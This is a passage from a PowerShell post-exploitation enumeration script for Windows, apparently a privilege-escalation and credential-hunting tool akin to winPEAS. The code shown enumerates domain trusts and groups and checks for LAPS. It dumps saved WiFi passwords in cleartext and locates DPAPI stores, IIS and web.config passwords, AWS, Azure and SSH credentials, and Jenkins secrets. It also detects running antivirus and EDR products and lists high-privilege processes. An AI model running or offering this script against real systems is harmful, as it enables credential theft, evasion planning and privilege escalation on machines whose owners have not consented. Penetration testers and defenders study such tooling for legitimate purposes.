        nltest /domain_trusts 2>$null | ForEach-Object { Write-Detail $_ }
    } catch {}

    Write-Info "Current Domain Groups for user:"
    try {
        net user $env:USERNAME /domain 2>$null | ForEach-Object { Write-Detail $_ }
    } catch {}

    Write-Info "Checking for LAPS (Local Administrator Password Solution)..."
    try {
        $laps = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft Services\AdmPwd" -ErrorAction SilentlyContinue
        if ($laps) {
            Write-Finding "LAPS is configured on this machine!"
            Write-Detail "-> If you can read ms-Mcs-AdmPwd attribute, you get the local admin password"
        } else {
            Write-Info "LAPS does not appear to be configured."
        }
    } catch { Write-Info "LAPS does not appear to be configured." }
}

# ═══════════════════════════════════════════════════════════════════════════
# 15. ADDITIONAL CREDENTIAL LOCATIONS
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "ADDITIONAL CREDENTIAL HUNTING"

Write-Info "Checking for WiFi passwords..."
try {
    $profiles = netsh wlan show profiles 2>$null
    if ($profiles -match "All User Profile") {
        $profiles | Select-String "All User Profile" | ForEach-Object {
            $profileName = ($_ -split ":")[-1].Trim()
            $key = netsh wlan show profile name="$profileName" key=clear 2>$null | Select-String "Key Content"
            if ($key) {
                Write-Finding "WiFi password found for '$profileName': $($key -split ':'| Select-Object -Last 1)"
            }
        }
    }
} catch {}

Write-Info "Checking for DPAPI master keys..."
$dpapiPaths = @(
    "$env:APPDATA\Microsoft\Credentials",
    "$env:LOCALAPPDATA\Microsoft\Credentials",
    "$env:APPDATA\Microsoft\Protect"
)
foreach ($dp in $dpapiPaths) {
    if (Test-Path $dp -ErrorAction SilentlyContinue) {
        $files = Get-ChildItem $dp -Recurse -ErrorAction SilentlyContinue
        if ($files) {
            Write-Info "DPAPI data found in: $dp ($($files.Count) items)"
        }
    }
}

Write-Info "Checking for IIS application pool credentials..."
$appHostConfig = "$env:SystemRoot\System32\inetsrv\config\applicationHost.config"
if (Test-Path $appHostConfig -ErrorAction SilentlyContinue) {
    $iisContent = Get-Content $appHostConfig -Raw -ErrorAction SilentlyContinue
    if ($iisContent -match "password") {
        Write-Finding "IIS applicationHost.config contains password fields!"
        Write-Detail "Path: $appHostConfig"
    }
}

# Check for common config files with credentials
Write-Info "Checking for application config files with credentials..."
$configPatterns = @(
    "C:\inetpub\wwwroot\web.config",
    "C:\inetpub\wwwroot\*\web.config",
    "C:\Users\*\.aws\credentials",
    "C:\Users\*\.azure\*",
    "C:\Users\*\.ssh\*",
    "C:\ProgramData\Jenkins\.jenkins\credentials.xml",
    "C:\ProgramData\Jenkins\.jenkins\secrets\master.key"
)
foreach ($cp in $configPatterns) {
    $matches = Get-Item $cp -ErrorAction SilentlyContinue
    foreach ($m in $matches) {
        Write-Finding "Config file found: $($m.FullName)"
    }
}

# ═══════════════════════════════════════════════════════════════════════════
# 16. PROCESS AND ANTIVIRUS INFORMATION
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "RUNNING PROCESSES & AV/EDR"

Write-Info "Checking for antivirus/EDR products..."
$avProcesses = @{
    "MsMpEng"        = "Windows Defender"
    "MsSense"        = "Microsoft Defender for Endpoint (EDR)"
    "SentinelAgent"  = "SentinelOne"
    "CylanceSvc"     = "Cylance"
    "CSFalcon"       = "CrowdStrike Falcon"
    "bdagent"        = "Bitdefender"
    "avp"            = "Kaspersky"
    "savservice"     = "Sophos"
    "SepMasterService" = "Symantec Endpoint Protection"
    "CarbonBlack"    = "VMware Carbon Black"
    "cb"             = "Carbon Black"
}

$runningProcs = Get-Process -ErrorAction SilentlyContinue
foreach ($avp in $avProcesses.Keys) {
    $found = $runningProcs | Where-Object { $_.Name -match $avp }
    if ($found) {
        Write-Info "AV/EDR Detected: $($avProcesses[$avp]) (PID: $($found.Id -join ', '))"
    }
}

Write-Info "Processes running as SYSTEM or other high-privilege users:"
Get-WmiObject Win32_Process -ErrorAction SilentlyContinue |
    ForEach-Object {
        try {
            $owner = $_.GetOwner()
            if ($owner.User -match "SYSTEM|Administrator" -and $_.Name -notmatch "svchost|csrss|wininit|services|lsass|smss") {
                Write-Detail "PID=$($_.ProcessId) | Name=$($_.Name) | User=$($owner.Domain)\$($owner.User)"
            }
        } catch {}
    }

# ═══════════════════════════════════════════════════════════════════════════
# 17. SUMMARY
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "ENUMERATION COMPLETE"
Write-Host ""
Write-Info "Review the findings above marked with [!] FINDING"
Write-Info "Cross-reference with:"
Write-Detail "- winPEAS:  https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS"
Write-Detail "- Seatbelt: https://github.com/GhostPack/Seatbelt"
Write-Detail "- PowerUp:  https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1"
Write-Detail "- Windows Exploit Suggester: systeminfo output -> wesng or wes.py"
Write-Host ""

if ($OutputFile -ne "") {
    Stop-Transcript | Out-Null
    Write-Info "Results saved to: $OutputFile"
}
